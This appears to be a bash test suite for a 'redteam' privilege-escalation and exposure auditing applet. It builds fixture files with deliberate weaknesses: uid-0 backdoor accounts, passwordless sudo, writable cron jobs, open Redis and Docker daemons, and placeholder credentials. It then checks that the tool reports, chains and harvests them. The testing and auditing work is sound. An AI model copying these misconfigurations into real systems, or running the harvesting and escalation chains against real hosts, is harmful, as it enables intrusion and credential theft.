#!/usr/bin/env bash
# tests/redteam.sh - behavioural suite for the `redteam` applet.
#
# Everything local runs against a fixture tree (--root) so the assertions do
# not depend on how the host happens to be configured; the network scan and the
# SUID walker are exercised against throw-away listeners and fixture files.
#
# Usage: bash tests/redteam.sh [path/to/busybox]
set -uo pipefail

BB="${1:-./dist/darwin-arm64/bin/busybox}"
if [ ! -x "$BB" ]; then
    echo "FAIL: busybox binary not executable: $BB" >&2
    exit 1
fi
BB="$(cd "$(dirname "$BB")" && pwd)/$(basename "$BB")"

PASS=0
FAIL=0
SKIP=0
FIX="$(mktemp -d "${TMPDIR:-/tmp}/redteam.XXXXXX")"
LISTENER_PID=""

# busybox dispatches on argv[0]: a binary mounted or renamed as /bb would try
# to run an applet called "bb". Always reach it through a link named busybox.
mkdir -p "$FIX/bin"
ln -sf "$BB" "$FIX/bin/busybox"
BB="$FIX/bin/busybox"

pass() { PASS=$((PASS + 1)); printf '  PASS  %s\n' "$1"; }
fail() { FAIL=$((FAIL + 1)); printf '  FAIL  %s\n' "$1" >&2; }
skip() { SKIP=$((SKIP + 1)); printf '  SKIP  %s\n' "$1"; }

cleanup() {
    [ -n "$LISTENER_PID" ] && kill "$LISTENER_PID" 2>/dev/null
    rm -rf "$FIX"
}
trap cleanup EXIT

assert_rc() {
    local got="$1" want="$2" msg="$3"
    if [ "$got" -eq "$want" ]; then pass "$msg"; else fail "$msg (rc=$got, want=$want)"; fi
}
assert_has() {
    local hay="$1" needle="$2" msg="$3"
    case "$hay" in
        *"$needle"*) pass "$msg" ;;
        *)
            fail "$msg (missing '$needle')"
            [ -n "${REDTEAM_DEBUG:-}" ] && printf '       got: %s\n' "$(printf '%s' "$hay" | head -3)"
            ;;
    esac
}
assert_lacks() {
    local hay="$1" needle="$2" msg="$3"
    case "$hay" in
        *"$needle"*) fail "$msg (unexpected '$needle')" ;;
        *) pass "$msg" ;;
    esac
}
assert_eq() {
    local got="$1" want="$2" msg="$3"
    if [ "$got" = "$want" ]; then pass "$msg"; else fail "$msg (got='$got', want='$want')"; fi
}

# ---------------------------------------------------------------- fixture
build_fixture() {
    local r="$1"

    mkdir -p "$r/etc/cron.d" "$r/etc/sudoers.d" "$r/etc/ssh" \
             "$r/etc/systemd/system" "$r/etc/redis" "$r/etc/docker" \
             "$r/etc/kubernetes" "$r/opt" "$r/.ssh" "$r/var/tmp"

    # accounts: root, a second uid-0 account, a normal user
    cat > "$r/etc/passwd" <<'EOF'
root:x:0:0:root:/root:/bin/sh
toor:x:0:0:backdoor:/root:/bin/sh
alice:x:1000:1000:Alice:/home/alice:/bin/bash
EOF
    chmod 644 "$r/etc/passwd"

    # hashes: root has none (empty field), alice has one
    cat > "$r/etc/shadow" <<'EOF'
root::19000:0:99999:7:::
alice:$6$salt$hashhashhash:19000:0:99999:7:::
EOF
    chmod 444 "$r/etc/shadow"

    # a passwordless ALL rule plus a drop-in that is world-writable
    cat > "$r/etc/sudoers" <<'EOF'
Defaults env_reset
Defaults env_keep += "LD_PRELOAD"
alice ALL=(ALL) NOPASSWD: ALL
alice ALL=(root) NOPASSWD: sudoedit /etc/shadow
EOF
    chmod 644 "$r/etc/sudoers"
    cat > "$r/etc/sudoers.d/90-x" <<'EOF'
alice ALL=(ALL) NOPASSWD: /usr/bin/vim
EOF
    chmod 666 "$r/etc/sudoers.d/90-x"

    # a root cron job that runs a script we can write
    cat > "$r/etc/crontab" <<'EOF'
SHELL=/bin/sh
* * * * * root /opt/backup.sh --incremental
EOF
    chmod 666 "$r/etc/crontab"
    cat > "$r/etc/cron.d/job" <<'EOF'
*/5 * * * * root /opt/backup.sh --full
EOF
    chmod 644 "$r/etc/cron.d/job"
    cat > "$r/opt/backup.sh" <<'EOF'
#!/bin/sh
tar -cf /dev/null /etc
EOF
    chmod 666 "$r/opt/backup.sh"

    # sshd with the three dangerous switches, and a readable private key
    cat > "$r/etc/ssh/sshd_config" <<'EOF'
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
X11Forwarding yes
UsePAM no
EOF
    chmod 600 "$r/etc/ssh/sshd_config"
    printf '%s\n' "-----BEGIN OPENSSH PRIVATE KEY-----" > "$r/.ssh/id_ed25519"
    chmod 644 "$r/.ssh/id_ed25519"

    # an exported filesystem that does not squash root
    mkdir -p "$r/etc"
    printf '%s\n' '/export *(rw,sync,no_root_squash,insecure)' > "$r/etc/exports"
    chmod 644 "$r/etc/exports"

    # daemons that answer without a credential
    printf '%s\n' 'bind 0.0.0.0' 'protected-mode no' > "$r/etc/redis/redis.conf"
    printf '%s\n' '{"hosts": ["tcp://0.0.0.0:2375"]}' > "$r/etc/docker/daemon.json"
    printf '%s\n' 'anonymous-auth: true' > "$r/etc/kubernetes/kubelet.conf"

    # a systemd unit that runs a writable binary
    printf '%s\n' '[Service]' 'ExecStart=/opt/backup.sh --daemon' \
        > "$r/etc/systemd/system/backup.service"
    chmod 644 "$r/etc/systemd/system/backup.service"

    # a setuid binary the caller owns: the walker must see it and classify it
    printf '#!/bin/sh\nexit 0\n' > "$r/opt/suid-tool"
    chmod 4755 "$r/opt/suid-tool"
}

build_fixture "$FIX"

run() { "$BB" redteam "$@" 2>&1; }
bb() { "$BB" "$@" 2>&1; }

echo "== interface"
out="$(run -L)"
assert_has "$out" "expose" "-L lists the expose module"
assert_has "$out" "modules" "-L prints a module table"

out="$(run nosuchmode)"; rc=$?
assert_rc "$rc" 2 "unknown mode exits 2"
assert_has "$out" "unknown mode" "unknown mode explains itself"

out="$(run expose)"; rc=$?
assert_rc "$rc" 2 "expose without --hosts exits 2"

out="$(run --only nosuch recon)"
assert_lacks "$out" "sev=HIGH" "--only with no match runs nothing"

echo "== fixture: accounts"
out="$(run privesc --root "$FIX" --only users)"
assert_has "$out" "UID0-DUPLICATE" "a second uid-0 account is reported"
assert_has "$out" "SHADOW-EMPTY-PW" "an account with no hash is reported"
assert_has "$out" "SHADOW-READABLE" "a readable shadow file is reported"
assert_has "$out" "sev=CRIT" "the uid-0 duplicate is CRIT"

echo "== fixture: sudo"
out="$(run privesc --root "$FIX" --only sudo)"
assert_has "$out" "SUDO-NOPASSWD-ALL" "a passwordless ALL rule is reported"
assert_has "$out" "SUDOERS-WRITABLE" "a writable sudoers drop-in is reported"
assert_has "$out" "SUDO-ENV-KEEP" "env_keep of LD_PRELOAD is reported"
assert_has "$out" "SUDO-SUDOEDIT-NOPASSWD" "a passwordless sudoedit is reported"

echo "== fixture: cron and launchd"
out="$(run privesc --root "$FIX" --only cron)"
assert_has "$out" "CRONTAB-WRITABLE" "a writable /etc/crontab is reported"
assert_has "$out" "CRON-WRITABLE-TARGET" "a root job that runs a writable script is CRIT"
assert_has "$out" "/opt/backup.sh" "the writable target is named"

echo "== fixture: ssh, keys and secrets"
out="$(run config --root "$FIX" --only ssh)"
assert_has "$out" "SSHD-EMPTY-PASSWORD" "PermitEmptyPasswords is reported"
assert_has "$out" "SSHD-ROOT-LOGIN" "PermitRootLogin is reported"
assert_has "$out" "SSH-KEY-PERMS" "a group/other-readable private key is reported"
assert_has "$out" "SSHD-PASSWORD-AUTH" "PasswordAuthentication is reported"

echo "== fixture: daemons, exports, units"
out="$(run config --root "$FIX" --only services)"
assert_has "$out" "REDIS-NO-AUTH" "redis with no requirepass is reported"
assert_has "$out" "DOCKER-TCP" "docker on an unencrypted TCP port is reported"
assert_has "$out" "KUBELET-ANON" "kubelet anonymous auth is reported"

out="$(run privesc --root "$FIX" --only nfs)"
assert_has "$out" "NFS-NO-ROOT-SQUASH" "no_root_squash is reported"
assert_has "$out" "NFS-INSECURE" "insecure export is reported"

out="$(run privesc --root "$FIX" --only units)"
assert_has "$out" "UNIT-EXEC-WRITABLE" "a unit running a writable binary is reported"

echo "== fixture: setuid walker"
out="$(run privesc --root "$FIX" --only suid)"
assert_has "$out" "SUID-SELF" "a setuid binary owned by the caller is classified"
assert_lacks "$out" "SUID-EXEC" "no escape is claimed for a non-root setuid binary"

echo "== fixture: writability proof"
out="$(run config --root "$FIX" --only perms -p)"
assert_has "$out" "PASSWD-WRITABLE" "a writable /etc/passwd is reported"
assert_has "$out" "state=PROVEN" "-p proves writability with open(O_WRONLY)"
out="$(run config --root "$FIX" --only perms)"
assert_has "$out" "state=CONFIRMED" "without -p the finding stays CONFIRMED"

echo "== exit codes and thresholds"
out="$(run privesc --root "$FIX")"; rc=$?
assert_rc "$rc" 3 "CRIT findings exit 3"
out="$(run privesc --root "$FIX" -f crit)"; rc=$?
assert_rc "$rc" 3 "crit findings exit 3 with --fail-on crit"
out="$(run privesc --root "$FIX" --only suid -f crit)"; rc=$?
assert_rc "$rc" 0 "no finding at the --fail-on level exits 0"

echo "== output formats"
out="$(run config --root "$FIX" -J)"
assert_has "$out" '"schema":1' "JSON carries the schema number"
assert_has "$out" '"counts"' "JSON carries severity counts"
if command -v jq >/dev/null 2>&1; then
    n="$(printf '%s' "$out" | jq -r '.findings | length')"
    [ "${n:-0}" -gt 5 ] && pass "JSON parses and finds $n findings" \
                        || fail "JSON findings count too small: ${n:-none}"
    sev="$(printf '%s' "$out" | jq -r '.findings | map(.severity_num) | max')"
    assert_eq "$sev" "4" "JSON max severity is crit"
else
    skip "jq not installed"
fi
out="$(run config --root "$FIX" -F ndjson)"
lines="$(printf '%s\n' "$out" | wc -l | tr -d ' ')"
first="$(printf '%s\n' "$out" | head -1)"
assert_has "$first" '"id":' "NDJSON emits one object per line"
[ "$lines" -ge 5 ] && pass "NDJSON emitted $lines lines" || fail "NDJSON too short ($lines)"

echo "== severity filter"
out="$(run config --root "$FIX" -s crit)"
assert_lacks "$out" "sev=MED" "-s crit drops MED findings"
assert_lacks "$out" "sev=LOW" "-s crit drops LOW findings"

echo "== chains"
out="$(run chains --root "$FIX" -s high)"
assert_has "$out" "cat=chain" "chains composes a plan from confirmed findings"
assert_has "$out" "NOPASSWD" "the chain quotes the sudo path"

echo "== determinism"
a="$(run privesc --root "$FIX" -q)"
b="$(run privesc --root "$FIX" -q)"
assert_eq "$a" "$b" "two identical runs produce identical output"

echo "== --out"
outfile="$FIX/report.json"
run recon --root "$FIX" -J -o "$outfile" >/dev/null
if [ -s "$outfile" ] && grep -q '"schema":1' "$outfile"; then
    pass "-o writes the report to a file"
else
    fail "-o did not write a JSON report"
fi

echo "== exposure scan"
PORT="${REDTEAM_TEST_PORT:-46379}"
printf 'PONG\r\n' > "$FIX/reply"
"$BB" nc -l -p "$PORT" < "$FIX/reply" >/dev/null 2>&1 &
LISTENER_PID=$!
sleep 0.3
out="$(run expose --hosts 127.0.0.1 --ports "$PORT" --timeout 400 --rate 100)"
assert_has "$out" "NET-OPEN" "the scanner finds a listening port"
assert_has "$out" "127.0.0.1:$PORT" "the finding names host:port"
kill "$LISTENER_PID" 2>/dev/null
wait "$LISTENER_PID" 2>/dev/null
LISTENER_PID=""

out="$(run expose --hosts 127.0.0.1 --ports 1 --timeout 200 --rate 100)"
assert_lacks "$out" "NET-OPEN" "a closed port is not reported"

echo "== container socket proof"
SOCKDIR="$FIX/var/run"
mkdir -p "$SOCKDIR"
if command -v python3 >/dev/null 2>&1; then
    python3 - "$SOCKDIR/docker.sock" <<'PY' &
import os, socket, sys
path = sys.argv[1]
if os.path.exists(path):
    os.unlink(path)
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.bind(path)
s.listen(1)
s.settimeout(15)
try:
    c, _ = s.accept()
    c.recv(200)
    c.sendall(b"HTTP/1.0 200 OK\r\n\r\n{\"ApiVersion\":\"1.41\"}")
    c.close()
except Exception:
    pass
PY
    SOCK_PID=$!
    # a cold python3 in a container can take a second; a too-short wait makes
    # the proof step race the listener and the finding stays OPEN
    sleep 1.5
    out="$(run privesc --root "$FIX" --only sockets -p)"
    assert_has "$out" "CONTAINER-SOCKET" "a reachable container socket is reported"
    assert_has "$out" "state=PROVEN" "the socket proof records the API answer"
    kill "$SOCK_PID" 2>/dev/null
    wait "$SOCK_PID" 2>/dev/null
else
    skip "python3 not installed"
fi

echo "== rule packs"
PACKS="$FIX/packs"
mkdir -p "$PACKS" "$FIX/root/etc"
printf 'needle-in-the-haystack\n' > "$FIX/root/etc/rt-hit"
chmod 644 "$FIX/root/etc/rt-hit"
cat > "$PACKS/local.rule" <<'EOF'
# a pack that exercises every part of the DSL the report depends on
check TEST-HIT
  title "the hit rule"
  category config/test
  severity high
  tags pack,unit
  cwe CWE-693
  attck T0001
  platform any
  when exists /etc/rt-hit
  read /etc/rt-hit
  contains needle
  prove read /etc/rt-hit
  hint "rotate the thing"
end

check TEST-MISS
  title "the miss rule"
  category config/test
  severity med
  tags unit
  when exists /etc/rt-hit
  read /etc/rt-hit
  contains text-that-is-not-there
end

check TEST-SKIP
  title "precondition is false"
  category config/test
  severity low
  when exists /etc/rt-never
  read /etc/rt-never
  contains anything
end

check TEST-COMMA
  title "comma, inside a title"
  category config/test
  severity low
  when exists /etc/rt-hit
  read /etc/rt-hit
  contains needle
end

check TEST-EXEC
  title "runs a command"
  category config/test
  severity low
  when exists /etc/rt-hit
  cmd echo rt-executed
  contains rt-executed
end
EOF
cat > "$PACKS/more.rule" <<'EOF'
check TEST-DIR-PACK
  title "loaded from a pack directory"
  category config/test
  severity info
  when exists /etc/rt-hit
  read /etc/rt-hit
  contains needle
end
EOF

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-*' -F json)"
assert_has "$out" '"id":"TEST-HIT"' "a pack rule is evaluated"
assert_has "$out" '"state":"CONFIRMED"' "a rule whose matchers all hold is CONFIRMED"
assert_has "$out" '"id":"TEST-MISS"' "a rule whose matcher fails is reported"
assert_has "$out" '"state":"REFUTED"' "a matcher that does not hold is REFUTED, not dropped"
assert_lacks "$out" 'TEST-SKIP' "a false precondition records nothing"
assert_has "$out" '"state":"REFUTED"' "a withheld 'cmd' rule is reported as REFUTED"
assert_has "$out" "allow-exec" "the withheld rule says why it did not run"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids TEST-HIT -p -q)"
assert_has "$out" "state=PROVEN" "-p upgrades a rule that has a proof step"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids TEST-EXEC -p -q)"
assert_has "$out" "state=CONFIRMED" "-p lets a 'cmd' matcher run"

out="$(run config --root "$FIX/root" --rules "$PACKS" --ids 'TEST-*' -F json)"
assert_has "$out" 'TEST-DIR-PACK' "--rules on a directory loads every pack file"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-*' --tags pack -F json)"
assert_has "$out" 'TEST-HIT' "--tags keeps a rule that carries the tag"
assert_lacks "$out" 'TEST-MISS' "--tags drops a rule that does not"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-*' -x TEST-MISS -F json)"
assert_lacks "$out" 'TEST-MISS' "--exclude removes one rule by id"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-*' -n)"
assert_has "$out" "would evaluate TEST-HIT" "--dry-run prints the rule plan"
assert_lacks "$out" "state=" "--dry-run runs nothing"

out="$(run -l --rules "$PACKS/local.rule")"
assert_has "$out" "TEST-HIT" "-l lists a pack rule"
assert_has "$out" "config/test" "-l shows the category-derived id and source"

out="$(run -l -u)"
assert_lacks "$out" "ENV-AWS-KEYS" "--no-builtin drops the compiled-in pack"
out="$(run -l)"
assert_has "$out" "ENV-AWS-KEYS" "the compiled-in pack is listed by default"

printf 'check BROKEN\n  severity high\n  read /etc/rt-hit\n' > "$PACKS/broken.rule"
out="$(run config --root "$FIX/root" --rules "$PACKS/broken.rule")"
assert_rc "$?" 2 "a pack without 'end' exits 2"
assert_has "$out" "not terminated" "the pack error names the problem"

out="$(run config --root "$FIX/root" --rules "$FIX/packs/not-here.rule")"
assert_rc "$?" 2 "a missing pack exits 2"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids TEST-NOPE --only rules -F json)"
assert_has "$out" '"findings":[]' "an id that matches nothing reports nothing"

echo "== report formats"
out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-HIT' -F sarif)"
assert_has "$out" '"version":"2.1.0"' "sarif carries the schema version"
assert_has "$out" '"ruleId":"TEST-HIT"' "sarif results name the rule"
assert_has "$out" '"security-severity"' "sarif carries a security-severity"
assert_has "$out" 'file:///' "sarif locates the artifact by URI"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-HIT' -F junit)"
assert_has "$out" '<?xml version="1.0"' "junit is XML"
assert_has "$out" '<testsuites' "junit has a testsuites root"
assert_has "$out" 'failures="1"' "a HIGH finding counts as a junit failure"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-HIT,TEST-MISS' -F junit)"
assert_has "$out" '<skipped' "a REFUTED rule is skipped, not failed, in junit"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-COMMA' -F csv)"
assert_has "$out" 'severity,sev_num,state,bucket,category' "csv has a header"
assert_has "$out" '"comma, inside a title"' "csv quotes a field that contains a comma"

out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-HIT' -F md)"
assert_has "$out" '| sev | score | bucket | state | id |' "markdown has a table header"
assert_has "$out" '| HIGH | 8.0 | now | CONFIRMED | TEST-HIT |' "markdown rows carry severity, score, queue and state"

out="$(run config --root "$FIX/root" -F bogus)"
assert_rc "$?" 2 "an unknown format exits 2"

echo "== targets, scope and deny"
cat > "$FIX/targets.txt" <<EOF
# a target file: host, range, unix socket, and a tag filter
127.0.0.1 #web
127.0.0.3-4 #web
EOF
out="$(run expose --targets "$FIX/targets.txt" --ports "$PORT" --timeout 200 -n)"
assert_has "$out" "3 host(s)" "a range in a target file expands"
out="$(run expose --targets "$FIX/targets.txt" --ports "$PORT" --timeout 200 -n --tags lab)"
assert_has "$out" "0 host(s)" "a tag filter drops every target without it"

out="$(run expose --targets "$FIX/targets.txt" --ports "$PORT" --timeout 200 --scope 10.0.0.0/8)"
assert_has "$out" "outside --scope" "--scope drops a host outside it"
assert_lacks "$out" "NET-OPEN" "an out-of-scope host is never probed"

out="$(run expose --hosts 127.0.0.1 --ports "$PORT" --timeout 200 -E "!127.0.0.1")"
assert_has "$out" "in --deny" "--deny drops a host"
assert_lacks "$out" "NET-OPEN" "a denied host is never probed"

if command -v python3 >/dev/null 2>&1; then
    python3 - "$FIX/var/run/rt.sock" <<'PY' &
import os, socket, sys
path = sys.argv[1]
os.makedirs(os.path.dirname(path), exist_ok=True)
if os.path.exists(path):
    os.unlink(path)
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.bind(path)
s.listen(2)
s.settimeout(20)
try:
    while True:
        c, _ = s.accept()
        c.recv(400)
        c.sendall(b"HTTP/1.0 200 OK\r\n\r\n{\"ok\":true}")
        c.close()
except Exception:
    pass
PY
    UNIX_PID=$!
    sleep 0.8
    printf 'unix:%s #local\n' "$FIX/var/run/rt.sock" > "$FIX/unix.txt"
    out="$(run expose --targets "$FIX/unix.txt" -p --timeout 400)"
    assert_has "$out" "EXP-UNIX-ANY" "a unix-socket target is reported"
    assert_has "$out" "state=PROVEN" "the socket proof records the answer"
    kill "$UNIX_PID" 2>/dev/null
    wait "$UNIX_PID" 2>/dev/null
else
    skip "python3 not installed (unix target)"
fi

echo "== profiles"
cat > "$FIX/profile.ini" <<'EOF'
# team defaults
[default]
modules = recon
severity = crit
format = json
prove = no

[wide]
modules = privesc,config
severity = info
format = text
deep = yes
EOF
out="$(run -c "$FIX/profile.ini" --root "$FIX")"
case "$out" in
    '{'*) pass "the default section supplies format=json" ;;
    *)    fail "profile format was not applied (got '${out%%$'\n'*}')" ;;
esac
out="$(run -c "$FIX/profile.ini#wide" --root "$FIX" | head -1)"
assert_has "$out" "mode=privesc,config" "the named section supplies modules"
out="$(run -c "$FIX/profile.ini#wide" --root "$FIX" -F json | head -1)"
case "$out" in
    '{'*) pass "a profile value is overridden by the command line" ;;
    *)    fail "the command line did not win over the profile" ;;
esac
printf '[default]\nbogus-key = 1\n' > "$FIX/badprof.ini"
out="$(run -c "$FIX/badprof.ini" --root "$FIX")"
assert_has "$out" "unknown key" "an unknown profile key is named"
out="$(run -c "$FIX/profile.ini#nosuch" --root "$FIX")"
assert_rc "$?" 2 "an unknown profile section exits 2"

echo "== evidence capture"
rm -rf "$FIX/ev"
out="$(run config --root "$FIX/root" --rules "$PACKS/local.rule" --ids 'TEST-HIT' --only rules -q -k "$FIX/ev")"
if [ -f "$FIX/ev/manifest.json" ]; then pass "evidence writes a manifest"; else fail "no manifest.json"; fi
EVN=$(ls "$FIX/ev"/0*.txt 2>/dev/null | wc -l | tr -d ' ')
assert_eq "$EVN" "1" "evidence writes one file per finding"
assert_has "$(cat "$FIX/ev/manifest.json" 2>/dev/null)" '"findings":1' "the manifest counts findings"
assert_has "$(cat "$FIX/ev"/0*-TEST-HIT.txt 2>/dev/null)" "id:        TEST-HIT" "the evidence file names the rule"

echo "== chain export"
out="$(run chains --root "$FIX" -B "$FIX/chains.json#json")"
assert_has "$(cat "$FIX/chains.json" 2>/dev/null)" '{"schema":1,"chains":[' "chains export as json"
out="$(run chains --root "$FIX" -B "$FIX/chains.sh#sh")"
assert_has "$(cat "$FIX/chains.sh" 2>/dev/null)" '#!/bin/sh' "chains export as a shell plan"
out="$(run chains --root "$FIX" -B "$FIX/chains.md")"
assert_has "$(cat "$FIX/chains.md" 2>/dev/null)" 'escalation chains' "chains default to markdown"
out="$(run chains --root "$FIX" -B "$FIX/x#bogus")"
assert_rc "$?" 2 "an unknown chain format exits 2"

echo "== harden module"
HR="$FIX/hroot"
mkdir -p "$HR/etc/pam.d" "$HR/etc/ld.so.conf.d" "$HR/etc/systemd/system"
printf 'auth required pam_permit.so\n' > "$HR/etc/pam.d/common-auth"
printf 'auth sufficient pam_permit.so\n' > "$HR/etc/pam.d/sudo"
printf '' > "$HR/etc/ld.so.preload"
printf '127.0.0.1 localhost\n' > "$HR/etc/hosts"
mkdir -p "$HR/Library/Application Support/com.apple.TCC"
printf 'SQLite format 3\0' > "$HR/Library/Application Support/com.apple.TCC/TCC.db"
chmod 666 "$HR/etc/ld.so.preload" "$HR/etc/hosts"
chmod 777 "$HR/etc/ld.so.conf.d"
out="$(run config --root "$HR" --only harden -q)"
assert_has "$out" "HARDEN-PAM-DIR" "a writable PAM directory is CRIT"
assert_has "$out" "HARDEN-PAM-SUDO-PERMIT" "pam_permit in the sudo stack is reported"
assert_has "$out" "HARDEN-HOSTS" "a writable /etc/hosts is reported"
case "$(uname -s)" in
    Darwin) assert_has "$out" "HARDEN-TCC-READ" "a readable TCC database is reported" ;;
    Linux)  assert_has "$out" "HARDEN-PAM-PERMIT" "pam_permit in the auth stack is reported"
            assert_has "$out" "HARDEN-LD-PRELOAD" "a writable ld.so.preload is reported" ;;
esac
assert_lacks "$out" "HARDEN-KPTR" "host sysctls are not read under --root"
out="$(run config --root "$HR" --only harden -p -q)"
assert_has "$out" "id=HARDEN-HOSTS state=PROVEN" "-p proves writability with open(O_WRONLY)"
out="$(run config --root "$FIX" --only harden -q)"
assert_lacks "$out" "HARDEN-LD-PRELOAD" "a clean fixture does not raise the hardening checks"

echo "== scoring"
out="$(run config --root "$HR" --only harden -q -s crit)"
assert_has "$out" "score=9.5" "a CRIT finding scores 9.5"
run config --root "$HR" --only harden --fail-on score:10 >/dev/null 2>&1
assert_rc "$?" 0 "--fail-on score:10 passes when nothing scores 10"
run config --root "$HR" --only harden --fail-on score:9.5 >/dev/null 2>&1
assert_rc "$?" 3 "--fail-on score:9.5 fails on the CRIT finding"
out="$(run config --root "$HR" --only harden -F csv)"
assert_has "$out" ",score" "the csv report carries the score column"
out="$(run config --root "$HR" --only harden -F sarif)"
assert_has "$out" '"score":9.5' "the sarif report carries the score"

echo "== --collect"
rm -rf "$FIX/case"
run config --root "$HR" --only harden -q -k "$FIX/case" >/dev/null 2>&1
if [ -f "$FIX/case/manifest.json" ]; then pass "-k writes the case manifest"; else fail "no case manifest"; fi
if [ -f "$FIX/case/collected.json" ]; then pass "-k writes the collected manifest"; else fail "no collected manifest"; fi
assert_has "$(cat "$FIX/case/collected.json" 2>/dev/null)" '"sha256":"' "each collected artifact carries a sha256"
CN=$(ls "$FIX/case"/*.txt 2>/dev/null | wc -l | tr -d ' ')
if [ "$CN" -ge 1 ]; then pass "-k writes one note per finding"; else fail "no per-finding note"; fi
rm -rf "$FIX/case2"
printf '[tiny]\ncollect-max = 4\n' > "$FIX/tiny.ini"
run config --root "$HR" --only harden -q -k "$FIX/case2" -c "$FIX/tiny.ini#tiny" >/dev/null 2>&1
assert_lacks "$(cat "$FIX/case2/collected.json" 2>/dev/null)" 'HARDEN-HOSTS' "--collect-max refuses a file over the bound"

echo "== parallel scan"
PAR="${REDTEAM_TEST_PORT2:-46519}"
printf 'PONG\r\n' > "$FIX/reply2"
PPIDS=""
p=0
while [ "$p" -lt 4 ]; do
    "$BB" nc -l -p "$((PAR + p))" < "$FIX/reply2" >/dev/null 2>&1 &
    PPIDS="$PPIDS $!"
    p=$((p + 1))
done
sleep 0.8
out="$(run expose --hosts 127.0.0.1 --ports "$PAR-$((PAR + 3))" --timeout 400 --rate 200 --only expose -j 8 -q)"
N=$(printf '%s\n' "$out" | grep -c "NET-OPEN")
assert_eq "$N" "4" "-j 8 finds every open port in one pass"
for pid in $PPIDS; do kill "$pid" 2>/dev/null; done
wait 2>/dev/null

echo "== port names"
out="$(run expose --hosts 127.0.0.1 --ports nosuchport --timeout 100 -n)"
assert_has "$out" "unknown port name" "an unknown port name is named"
out="$(run expose --hosts 127.0.0.1 --ports redis,web,k8s --timeout 100 -n)"
assert_rc "$?" 0 "the port presets are accepted"
printf '127.0.0.1:redis #cache\n' > "$FIX/svc.txt"
out="$(run expose --targets "$FIX/svc.txt" --timeout 100 -n)"
assert_has "$out" "1 host(s)" "host:service in a target line is understood"

echo "== plugins"
cat > "$FIX/plug.sh" <<'PLEOF'
#!/bin/sh
echo '{"id":"PLUG-ONE","severity":"high","state":"proven","category":"privesc/acme","artifact":"/etc/passwd","title":"plugin finding","evidence":"ran in '"$REDTEAM_MODE"'","poc":"do it","cwe":"CWE-269","attack":"T1611"}'
echo '{"id":"PLUG-TWO","severity":"low","category":"config/acme","artifact":"/etc/group","title":"second finding"}'
PLEOF
chmod +x "$FIX/plug.sh"
out="$(run config --root "$FIX" --only rules --plugin "acme=$FIX/plug.sh" -q)"
assert_has "$out" "id=PLUG-ONE state=PROVEN" "a plugin finding arrives with its state"
assert_has "$out" "sev=LOW cat=config/acme" "a plugin finding keeps its category"
out="$(run config --root "$FIX" --only rules --plugin "acme=$FIX/plug.sh" -F json)"
assert_has "$out" '"cwe":"CWE-269"' "a plugin finding keeps its CWE"
out="$(run config --root "$FIX" --only rules --plugin "bad=false" -q)"
assert_has "$out" "PLUGIN-FAILED" "a plugin that exits non-zero is a finding"
assert_has "$out" "state=REFUTED" "a failed plugin is REFUTED, not silent"

echo "== templates"
cat > "$FIX/report.tpl" <<'TPLEOF'
{{host}} mode={{mode}} findings={{count}} crit={{crit}}
{{#findings}}- {{severity}} {{score}} {{id}} {{artifact}} :: {{title}}
{{/findings}}{{unknownkey}} end
TPLEOF
out="$(run config --root "$HR" --only harden --template "$FIX/report.tpl")"
assert_has "$out" "mode=config findings=" "a template sees the run summary"
assert_has "$out" "- CRIT 9.5 HARDEN-PAM-DIR" "a template loop sees each finding"
assert_has "$out" "{{unknownkey}}" "an unknown template key stays visible"

echo "== baseline"
run config --root "$HR" --only harden -J -o "$FIX/base.json" >/dev/null 2>&1
out="$(run config --root "$HR" --only harden --baseline "$FIX/base.json")"
assert_has "$out" "BASELINE-SUMMARY" "a baseline run reports the comparison"
assert_has "$out" "0 new" "the same tree yields no new findings"
rm -f "$HR/etc/hosts"
out="$(run config --root "$HR" --only harden --baseline "$FIX/base.json" -q)"
assert_has "$out" "BASELINE-FIXED" "a finding that disappeared is reported as fixed"
out="$(run config --root "$HR" --only harden --baseline "$FIX/nosuch.json" 2>&1)"
assert_rc "$?" 2 "an unreadable baseline exits 2"

echo "== pack variables and include"
cat > "$FIX/inc-part.rule" <<'ILEOF'
check INC-ONE
  title "included from another file"
  category config/test
  severity low
  when exists @p@
  read @p@
  contains needles
end
ILEOF
cat > "$FIX/inc-main.rule" <<'ILEOF'
include inc-part.rule
check INC-TWO
  title "the including file"
  category config/test
  severity info
  when exists @p@
  read @p@
  contains needles
end
ILEOF
printf 'needles\n' > "$HR/etc/inc.txt"
out="$(run config --root "$HR" --rules "$FIX/inc-main.rule" --ids 'INC-*' --vars p=/etc/inc.txt -q)"
assert_has "$out" "id=INC-ONE state=CONFIRMED" "an included pack runs"
assert_has "$out" "id=INC-TWO" "the including pack runs"
out="$(run config --root "$HR" --rules "$FIX/inc-main.rule" --ids 'INC-*' --vars p=/etc/nope -q)"
assert_lacks "$out" "INC-ONE" "a variable is substituted into the path"

echo "== harvest (secrets, redacted)"
HV="$FIX/hroot2"
mkdir -p "$HV/.aws" "$HV/.ssh" "$HV/etc"
printf 'aws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n' \
    > "$HV/.aws/credentials"
printf 'postgresql://app:S3cr3tPassw0rd@db.internal:5432/prod\n' > "$HV/.pgpass"
printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n' \
    > "$HV/.ssh/id_ed25519"
out="$(run harvest --root "$HV" -q)"
assert_has "$out" "HARVEST-AWS-ACCESS-KEY" "an AWS access key id is harvested"
